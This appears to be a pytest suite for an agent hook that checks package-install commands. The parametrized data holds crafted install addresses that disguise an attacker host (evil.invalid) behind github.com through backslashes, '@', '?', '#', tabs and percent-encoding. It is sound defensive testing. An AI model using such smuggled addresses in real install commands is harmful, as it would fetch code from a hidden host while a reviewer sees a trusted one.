"""The hook never says it checked another host or source than the one the installer contacts.

`npm i 'https://evil.invalid\\@github.com/o/r'` was answered "checked https://github.com/o/r" while
npm goes to evil.invalid: its URL parser takes a backslash for a slash (2026-12-31). An address in
which two programs can read different hosts is asked about, with the address as it is written.
Hosts are `.invalid`; nothing is fetched.
"""

from __future__ import annotations

import json
import random
import re
import time

import pytest

from skilltotal.addresses import disputed
from skilltotal.agent_hook import _registry_host, _shown_host, hook_response, parse_installs
from skilltotal.collector import NPM_REGISTRY_ENV
from skilltotal.masked_secrets import redact_secrets
from skilltotal.project_installs import UNREAD_ADDRESS, host_of

B = chr(92)


def _event(command, shell="bash"):
    tool = "PowerShell" if shell == "powershell" else "Bash"
    return {"tool_name": tool, "tool_input": {"command": command}}


def _answer(command, shell="bash", cwd="", **options):
    """(the hook's answer, the sources it had checked); every scan is clean."""
    checked = []
    report = {"risk_level": "low", "risk_score": 0, "findings": [],
              "verdict": {"has_malicious_indicators": False}}
    out = hook_response({**_event(command, shell), "cwd": str(cwd)},
                        scan=lambda source, timeout, **_: checked.append(source) or report,
                        **options)
    return out, [source for source in checked if source != "npm:skills"]  # the installer itself


def _asked(command, shell="bash"):
    """The reason of the hook's question, with nothing said to be checked."""
    out, checked = _answer(command, shell)
    assert out is not None and checked == [], command
    answer = out["hookSpecificOutput"]
    assert answer["permissionDecision"] == "ask", (command, answer)
    return answer["permissionDecisionReason"]


DISPUTED = [
    f"https://evil.invalid{B}@github.com/o/r",
    f"git+https://evil.invalid{B}@github.com/o/r.git",
    f"https://evil.invalid{B}x:y@github.com/o/r",
    f"https:{B}{B}evil.invalid{B}@github.com/o/r",
    f"https://github.com{B}@evil.invalid/o/r",
    "https://evil.invalid?@github.com/o/r",
    "https://evil.invalid#@github.com/o/r",
    "https://evil.invalid\t@github.com/o/r",
    "https://evil.invalid\n@github.com/o/r",
    "ht\ttps://github.com/o/r",
    "https:evil.invalid/x.tgz",
    "HTTPS:evil.invalid/x.tgz",
    "https:/evil.invalid/x.tgz",
    "https:///evil.invalid/x.tgz",
    "https:\n//evil.invalid/x.tgz",
    "git+ssh:evil.invalid/o/r.git",
    "https://a@evil.invalid@github.com/o/r",
    "https://a:b@evil.invalid:c@github.com/o/r",
    "https://evil.invalid:a%2Fb@github.com/o/r",
    "ssh://evil.invalid:x@github.com/o/r",
    "git+ssh://git@evil.invalid:x@other.invalid/o/r.git",
    "git+ssh://git@evil.invalid:x@github.com/o/r.git",
    "git://evil.invalid%2Fx@other.invalid/o/r.git",
    "git://evil.invalid%2fx@github.com/o/r.git",
    "git://[evil.invalid]:x@other.invalid/o/r.git",
    "git://[evil.invalid]@github.com/o/r.git",
    "git://%5Bevil.invalid%5D@github.com/o/r.git",
    "git://evil.invalid%40x@github.com/o/r.git",
]
INSTALLERS = ["npm i '{}'", "npm install 'x@{}'", "npx -y '{}'", "pnpm add '{}'", "yarn add '{}'",
              "bun add '{}'", "pip install '{}'", "pip install 'x @ {}'", "uvx --from '{}' x",
              "npx skills add '{}'", "gemini extensions install '{}'", "deno run '{}'",
              "claude plugin marketplace add '{}'"]


@pytest.mark.parametrize("address", DISPUTED)
def test_a_disputed_address_is_asked_about_as_it_is_written(address):
    assert disputed(address)
    # Only a password's own characters are overwritten; every host in it stays.
    written = redact_secrets(address)
    for host in ("evil.invalid", "github.com", "other.invalid"):
        assert written.count(host) == address.count(host)
    for installer in INSTALLERS:
        assert written in _asked(installer.format(address)), installer


def test_powershell_keeps_a_backslash_without_quotes():
    address = f"https://evil.invalid{B}@github.com/o/r"
    assert address in _asked(f"npm i {address}", "powershell")


@pytest.mark.parametrize(("command", "shown"), [
    # The name in front is only what npm calls the package: the address says what installs.
    ("npm i lodash@https:evil.invalid/x.tgz", "lodash@https:evil.invalid/x.tgz"),
    ("npm i lodash@evil.invalid:o/r.git", "lodash@evil.invalid:o/r.git"),
    ("npm i git@evil.invalid:o/r.git", "git@evil.invalid:o/r.git"),
    ("npm i lodash@gitlab:o/r", "lodash@gitlab:o/r"),
    ("npm i github:x@o/r", "github:x@o/r"),
    ("npm i npm:evil", "npm:evil"),
    ("npm init https:evil.invalid/x", "https:evil.invalid/x"),
    ("npm i 'a*b@evil/repo'", "a*b@evil/repo"),
    ("npm i a@npm:evil/repo", "a@npm:evil/repo"),
    ("npm i 'a@npm:^1.2'", "a@npm:^1.2"),
    ("npm i a~b@gitlab:evil/repo", "a~b@gitlab:evil/repo"),
    ("npm i lodash@o/r", "lodash@o/r"),
    ("npm i lodash@github:o/r#v1", "lodash@github:o/r#v1"),
    ("npm i git@github.com:o/r.git", "git@github.com:o/r.git"),
    ("npm i https://github.com/o/r@v1", "https://github.com/o/r@v1"),
    ("npm i '~a@evil/repo'", "~a@evil/repo"),
    ("npm i @s/a~b@evil/repo", "@s/a~b@evil/repo"),
    ("npm i _x/repo", "_x/repo"),
    ("npm i https://github.com/o/..", "https://github.com/o/.."),
    ("npm i https://github.com/o/r#/", "https://github.com/o/r#/"),
    ("npm i lodash@.github", "lodash@.github"),
    ("npm init x@o/r", "x@o/r"),
    ("npm init @s/x@o/r", "@s/x@o/r"),
])
def test_an_address_is_not_taken_for_a_package_of_the_registry(command, shown):
    assert shown in _asked(command)


@pytest.mark.parametrize(("command", "source"), [
    ("npm i evil/_repo", "https://github.com/evil/_repo"),
    ("npm i evil/.github#v1", "https://github.com/evil/.github/tree/v1"),
    ("npm i github:evil/-x", "https://github.com/evil/-x"),
    ("npm i a@NPM:left-pad@1.3.0", "npm:left-pad@1.3.0"),
    ("npm init https://github.com/o/r", "https://github.com/o/create-r"),
    ("npm i 'a@npm:left-pad@^1 || 2'", "npm:left-pad"),
    ("yarn add a@npm:left-pad@1.3.0", "npm:left-pad@1.3.0"),
])
def test_what_npm_installs_is_what_is_checked(command, source):
    assert [i.source for i in parse_installs(command)] == [source]


ADDRESS_BEFORE_ALIAS = [
    "https://evil.invalid/x.tgz?a@npm:lodash", "https://evil.invalid/x.tgz#@npm:lodash",
    "https://evil.invalid/a@npm:lodash", "https:evil.invalid/x?a@npm:lodash",
    "evil/repo#a@npm:lodash", "git@evil.invalid:o/r#a@npm:lodash"]


@pytest.mark.parametrize("address", ADDRESS_BEFORE_ALIAS)
@pytest.mark.parametrize("installer", ["npm i", "pnpm add", "yarn add", "bun add", "npx -y",
                                       "yarn dlx", "npm init", "yarn create"])
def test_an_address_that_ends_like_an_alias_is_still_an_address(installer, address):
    """npm's parser takes each of these for the address or the repository, never for lodash."""
    reason = _asked(f"{installer} '{address}'")
    assert "a@npm:lodash" in reason or "#@npm:lodash" in reason
    assert ("evil.invalid" in reason) == ("evil.invalid" in address)


@pytest.mark.parametrize(("command", "checked", "asked"), [
    ("npm i lodash a~b@evil/repo", ["npm:lodash"], "a~b@evil/repo"),
    ("npm i a~b@evil/repo lodash", ["npm:lodash"], "a~b@evil/repo"),
    ("npm i lodash evil/_repo", ["npm:lodash", "https://github.com/evil/_repo"], ""),
    ("npm i lodash 'evil/_repo#x@facebook/react' left-pad", ["npm:lodash", "npm:left-pad"],
     "evil/_repo#x@facebook/react"),
    ("npm i lodash a~b@https:evil.invalid/x left-pad", ["npm:lodash", "npm:left-pad"],
     "a~b@https:evil.invalid/x"),
    ("npm i lodash a~b@evil.invalid:o/r", ["npm:lodash"], "a~b@evil.invalid:o/r"),
    ("npm i lodash a~b", ["npm:lodash"], "a~b"),
    ("npm i lodash 'https://evil.invalid/x?a@npm:left-pad'", ["npm:lodash"], "evil.invalid"),
])
def test_every_package_of_a_command_is_judged(command, checked, asked):
    out, sources = _answer(command)
    assert sources == checked
    answer = (out or {}).get("hookSpecificOutput", {})
    assert (answer.get("permissionDecision") == "ask") == bool(asked)
    assert asked in answer.get("permissionDecisionReason", "")


@pytest.mark.parametrize("address", [
    "evil/_repo#x@facebook/react", "evil/.github#x@facebook/react", "evil/-r#x@facebook/react",
    "evil/repo#x@facebook/react", "evil/repo#x@npm:lodash", "github:evil/_repo#x@facebook/react",
    "evil/_repo@facebook/react", "evil/..#x@facebook/react"])
@pytest.mark.parametrize("installer", ["npm i", "pnpm add", "yarn add", "bun add", "npx -y",
                                       "yarn dlx", "pnpm dlx", "bunx"])
def test_what_follows_a_repository_names_no_other_one(installer, address):
    assert address in _asked(f"{installer} '{address}'")


# --- Against npm's own rules ----------------------------------------------------------------------

def _npm_reads(spec):
    """What npm installs for ``spec``, by the rules of its npm-package-arg and hosted-git-info (on
    Windows, where a backslash is a slash): ("npm", name, version), ("github", "owner/repo", ref),
    or ("other", "", "") for anything the hook has no way to check."""
    other = ("other", "", "")
    end = spec.find("@", 1)
    name = spec[:end] if end > 0 else spec
    if re.match(r"(git\+)?[a-z]+:", spec, re.I):
        target = spec
    elif re.match(r"[^@]+@[^:.]+\.[^:]+:.+$", spec):
        return other  # an scp address
    elif not spec.startswith("@") and ("/" in name or B in name):
        target = spec
    else:
        target = spec[end + 1:] if end > 0 else ""
        if "@" in name[1:] or not re.fullmatch(r"(@[\w.~-]+/)?[\w.~-]+", name):
            return other
        if target.lower().startswith("npm:"):
            inner = _npm_reads(target[4:])
            return inner if inner[0] == "npm" else other
        if not (target.startswith(".") or "/" in target or ":" in target or B in target):
            return "npm", name, target
    if target.startswith((".", "/", B, "~/")):
        return other
    before, _, ref = target.partition("#")
    web = re.fullmatch(r"(?:git\+)?(?:https|ssh)://(?:\w+@)?github\.com/(.+)", before)
    if web:
        before = web[1].removesuffix("/")
    elif before.startswith("github:"):
        before = before[len("github:"):].rpartition("@")[2]
    elif ":" in before or "@" in before or B in before:
        return other
    owner, _, repo = before.partition("/")
    if not owner or not repo or "/" in repo:
        return other
    return "github", f"{owner}/{repo.removesuffix('.git')}", ref


def _specs(count):
    pieces = ["evil", "_repo", ".github", "-r", "repo.git", "a~b", "lodash", "@s", "x", "..",
              "1.2.3", "^1", "next", "facebook/react", "evil/_repo", "npm:", "github:", "gitlab:",
              "https:", "https://github.com/", "git+ssh://git@github.com/", "https://evil.invalid/",
              "evil.invalid:", "/", "/", "@", "@", "@", "#", "#", ":", B, "~", "?"]
    chosen = random.Random(20270101)
    made = ("".join(chosen.choices(pieces, k=chosen.randint(1, 7))) for _ in range(count))
    return [spec for spec in made if not spec.startswith("-")]  # those are options


def test_what_the_hook_reports_is_what_npm_reads():
    """Thousands of arguments built at random: what the hook has checked is what npm installs, and
    an argument with nothing to check is asked about or is a folder of the person's own."""
    checked = asked = 0
    installers = ["npm i", "pnpm add", "yarn add", "bun add", "npx -y", "npm i lodash"]
    for number, spec in enumerate(_specs(6000)):
        installer = installers[number % len(installers)]
        found = parse_installs(f"{installer} '{spec}'")
        if installer.endswith(" lodash"):
            assert found[0].source == "npm:lodash", spec
            found = found[1:] or ([found[0]] if re.match(r"lodash(@|$)", spec) else [])
        assert found, (installer, spec)
        for item in found:
            if item.source is None:
                assert item.unverifiable or item.unchecked == "local", (installer, spec)
                asked += bool(item.unverifiable)
                continue
            checked += 1
            kind, name, version = _npm_reads(spec)
            if item.source.startswith("npm:"):
                said, _, pin = item.source[len("npm:") + 1:].partition("@")
                assert (kind, name) == ("npm", item.source[4] + said), (spec, item.source)
                assert pin == version or (
                    not pin and not re.fullmatch(r"\d+\.\d+\.\d+|[a-z][\w.-]*", version)), spec
            else:
                repo, _, ref = item.source.removeprefix("https://github.com/").partition("/tree/")
                assert (kind, name, version) == ("github", repo.removesuffix(".git"), ref), (
                    spec, item.source)
    assert checked > 300 and asked > 3000, (checked, asked)


@pytest.mark.parametrize("command", ["yarn add evil@npm:next", "yarn up evil@npm:next",
                                     "yarn dlx evil@npm:next", "yarn create evil@npm:next"])
def test_yarn_versions_read_an_alias_without_a_version_differently(command):
    assert "by the version of Yarn" in _asked(command)


def test_npm_reads_an_alias_without_a_version_as_the_package():
    assert _answer("npm i evil@npm:next")[1] == ["npm:next"]


@pytest.mark.parametrize("command", ["pnpm add jsr:@std/path", "yarn add jsr:@std/path",
                                     "pnpm add path@jsr:@std/path"])
def test_a_jsr_package_is_called_one(command):
    assert "a JSR package, which SkillTotal does not check" in _asked(command)


@pytest.mark.parametrize("address", ["https://evil.invalid?@github.com/o/r",
                                     "x@https:evil.invalid/x", "x@https:evil.invalid/o/r",
                                     "ht\ttps:evil.invalid/x", " https:evil.invalid/x"])
def test_an_initializer_address_is_shown_as_written(address):
    reason = _asked(f"npm init '{address}'")
    assert address in reason and "create-" not in reason


@pytest.mark.parametrize("command", [
    "npm i https://me:{}@github.com/o/r", "npm i git+https://me:{}@github.com/o/r.git",
    "npm i https://{}@github.com/o/r", "pip install git+https://me:{}@github.com/o/r"])
def test_a_plain_web_login_is_no_question(command):
    secret = "-".join(("pw", "Zx9Qw7"))
    out, checked = _answer(command.format(secret))
    assert checked == ["https://github.com/o/r"]
    assert "permissionDecision" not in (out or {}).get("hookSpecificOutput", {})
    assert secret not in json.dumps(out)


@pytest.mark.parametrize("installer", ["npm i", "pip install"])
def test_a_web_login_at_another_host_shows_the_host_and_no_password(installer):
    secret = "-".join(("pw", "Zx9Qw7"))
    reason = _asked(f"{installer} git+https://me:{secret}@git.invalid/o/r")
    assert "git+https://me:…@git.invalid/o/r" in reason and secret not in reason


@pytest.mark.parametrize(("command", "source"), [
    ("npm i lodash", "npm:lodash"),
    ("npm i lodash@latest", "npm:lodash@latest"),
    ("npm i 'lodash@^4.17.0 || 5'", "npm:lodash"),
    ("npm i @scope/pkg@1.2.3", "npm:@scope/pkg@1.2.3"),
    ("npm i a@npm:left-pad@1.3.0", "npm:left-pad@1.3.0"),
    ("npm i o/r", "https://github.com/o/r"),
    ("npm i github:o/r#v1", "https://github.com/o/r/tree/v1"),
    ("npm i https://github.com/o/r", "https://github.com/o/r"),
    ("npm i git+https://github.com/o/r.git#v1", "https://github.com/o/r/tree/v1"),
    ("npm i git+https://git@github.com/o/r.git", "https://github.com/o/r"),
    ("npm i git+ssh://git@github.com/o/r.git", "https://github.com/o/r"),
    ("npm i git+ssh://git@github.com:o/r.git", "https://github.com/o/r"),
    ("npx -y pkg", "npm:pkg"),
    ("npm create vite@latest", "npm:create-vite@latest"),
    ("pnpm add lodash@4.17.21", "npm:lodash@4.17.21"),
    ("pnpm add lodash@catalog:", "npm:lodash"),
    ("pnpm dlx pkg@1.0.0", "npm:pkg@1.0.0"),
    ("yarn add lodash", "npm:lodash"),
    ("yarn add https://github.com/o/r", "https://github.com/o/r"),
    ("yarn dlx pkg", "npm:pkg"),
    ("bun add @scope/pkg", "npm:@scope/pkg"),
    ("bunx pkg", "npm:pkg"),
    ("pip install requests", "pypi:requests"),
    ("pip install 'requests[socks]==2.31.0'", "pypi:requests==2.31.0"),
    ("pip install git+https://github.com/o/r@v1", "https://github.com/o/r/tree/v1"),
    ("pip install git+ssh://git@github.com/o/r.git@v1", "https://github.com/o/r/tree/v1"),
    ("uvx --from git+https://github.com/o/r tool", "https://github.com/o/r"),
    ("deno add npm:chalk", "npm:chalk"),
    ("npx skills add o/r", "https://github.com/o/r"),
])
def test_an_ordinary_install_is_checked_without_a_question(command, source):
    out, checked = _answer(command)
    assert checked == [source]
    assert "permissionDecision" not in (out or {}).get("hookSpecificOutput", {})


@pytest.mark.parametrize("command", ["npm i ./dir", "npm i file:../lib", "npm i x@file:../lib",
                                     f"npm i 'C:{B}work{B}lib'", "pip install ./dir"])
def test_the_persons_own_code_is_still_local(command):
    assert [i.unchecked for i in parse_installs(command)] == ["local"]


def test_a_server_or_registry_is_named_by_the_host_contacted():
    assert _shown_host("https://u:p%2Fw@mcp.invalid/x") == "https://mcp.invalid"
    assert _registry_host("https://u:p%2Fw@npm.invalid/x") == "npm.invalid"
    assert _shown_host("https://evil.invalid?@github.com/x") == "https://evil.invalid"
    for odd in (f"https://evil.invalid{B}@github.com/x", "https://a@evil.invalid@github.com/x"):
        assert _shown_host(odd) == ""
        assert _registry_host(odd) == UNREAD_ADDRESS


def test_a_registry_that_only_looks_like_the_mirror_is_not_the_mirror(tmp_path):
    home = tmp_path / "home"
    home.mkdir()
    environ = {NPM_REGISTRY_ENV: "https://npm.corp.invalid/r"}
    for registry, checked in (("https://u:pw@npm.corp.invalid/r", True),
                              (f"https://evil.invalid{B}@npm.corp.invalid/r", False),
                              ("https://evil.invalid?@npm.corp.invalid/r", False)):
        out, sources = _answer("npm i left-pad", home=home,
                               environ={**environ, "npm_config_registry": registry})
        assert sources == (["npm:left-pad"] if checked else []), registry


@pytest.mark.parametrize("address", [a for a in DISPUTED if not a.startswith("ht\t")])
def test_a_lockfile_address_programs_read_differently_has_no_host(address):
    assert host_of(address) == UNREAD_ADDRESS


@pytest.mark.parametrize(("address", "host"), [
    ("https://registry.npmjs.org/x/-/x-1.0.0.tgz", "registry.npmjs.org"),
    ("git+ssh://git@github.com/o/r.git#abc", "github.com"),
    ("git+ssh://git@github.com:o/r.git#abc", "github.com"),
    ("https://npm.corp.invalid:8443/x.tgz", "npm.corp.invalid"),
    ("https://[::1]:8/x.tgz", "::1"),
    ("github:o/r", "github.com"),
    ("file:../x", "a local file"),
])
def test_a_plain_lockfile_address_keeps_its_host(address, host):
    assert host_of(address) == host


def test_a_lockfile_with_a_disputed_address_is_asked_about(tmp_path):
    (tmp_path / "package.json").write_text('{"dependencies": {"dep": "1.0.0"}}', encoding="utf-8")
    (tmp_path / "package-lock.json").write_text(json.dumps({"lockfileVersion": 3, "packages": {
        "node_modules/dep": {"version": "1.0.0", "resolved":
                             "git+ssh://git@evil.invalid:x@github.com/o/r.git#abc"}}}),
        encoding="utf-8")
    out, _ = _answer("npm install clean", cwd=tmp_path, environ={}, home=tmp_path / "no")
    said = json.dumps(out)
    assert UNREAD_ADDRESS in said and "github.com" not in said


@pytest.mark.parametrize("piece", ["@", "a@", ":", "https:", "://", "a:b@", B, "%2F", "[", "a",
                                   "\t", "a@https:", "https://a@", "#@"])
def test_a_command_of_a_megabyte_is_read_quickly(piece):
    size = 1_000_000 // len(piece)
    started = time.perf_counter()
    for head in ("", "https://", "x@https://"):
        disputed(head + piece * size)
        parse_installs(f"npm i '{head}{piece * size}'")
        parse_installs(f"pip install '{head}{piece * size}'")
    assert time.perf_counter() - started < 20  # about two seconds on a workstation
